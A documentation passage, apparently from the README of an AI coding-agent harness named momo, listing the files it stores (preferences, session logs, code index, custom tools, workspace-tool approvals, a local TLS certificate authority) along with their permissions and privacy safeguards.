└── tls/                     # only with --web-tls auto (folder 0700, keys 0600)
    ├── momo-ca.pem          # the CA certificate you trust on your devices
    ├── momo-ca.key          # the CA's private key — never share
    ├── momo-ca.json         # the names the CA may vouch for
    ├── server.pem / .key    # this machine's HTTPS certificate
    └── server.json          # the names it covers, and its expiry
```

| Path | What | Notes |
|---|---|---|
| `prefs.json` | Provider, model, thinking level and history, code index settings, guides, companion idle recap, run mode and output view, reply cap (`/max-output-tokens`), undo history (`/undo-max`), loop guard (`/loop-guard`) | Security switches (`/net`, `/net-confirm`, `/tools on\|off`, `/run-confirm`) are never saved. Per-mode tool choices live in the session, not here |
| `sessions/*.json` | Messages, mode, model, host, workdir, context settings, active skills, per-mode tool choices, plan, input history | Saved after every reply; the auth token is never stored. Delete them from the web UI's session drawer |
| `sessions/*.log` | Every request, response, tool call and token count | Secret request headers are masked |
| `index/*.pickle` | The code index, named by a hash of the workdir | Mode `0600`; only loaded if it is yours and not writable by others |
| `runs/<session>/rN.log` | Fallback for `run_command` logs when the workdir's `.momo/` is read-only or a symlink (normally they are in `<workdir>/.momo/runs/`) | Last 20 per session; deleted on `/clear`, `/new` and session load; other sessions' folders removed after 3 days. Logs from before `.momo/` empty themselves this way |
| `tools/*.py` | Your custom tools, see [Adding a tool](#adding-a-tool) | Code that runs inside momo: loaded only if the folder and file are yours and not writable by others. Never read from the workdir |
| `workspace-tools-approved.json` | Fingerprints of the [workspace tools](#workspace-tools) you approved or denied (workdir, name, code, interpreter) | Kept here so a repository cannot approve its own tools; any change to the code asks again |
| `search_sources/*.json` | Your own `web_search` sources: ones you wrote, and ones saved with `/search-sources save` | Loaded after the shipped sources; a file with a shipped name overrides it. Never read from the workdir. Specs may not hold credential headers |
| `tls/` | momo's local CA and HTTPS certificate | Deleting it creates a new CA on the next `--web-tls auto` start; every device must trust it again |

In each workdir: `.momo/` (scratchpad, `plan.md` while a plan exists, `runs/` command logs, `checkpoints/` file copies for undo until `/keep`; see [Scratchpad and the `.momo/` folder](#scratchpad-and-the-momo-folder)). Elsewhere: `conversation-<timestamp>.md` from `/export`, and the web UI's theme, view and notification settings in each browser's `localStorage`. The `/token` value and the web UI access token are never stored anywhere.

Keep `~/.momo-harness/` private: sessions and logs contain your conversations, tool output from your code and your project paths.
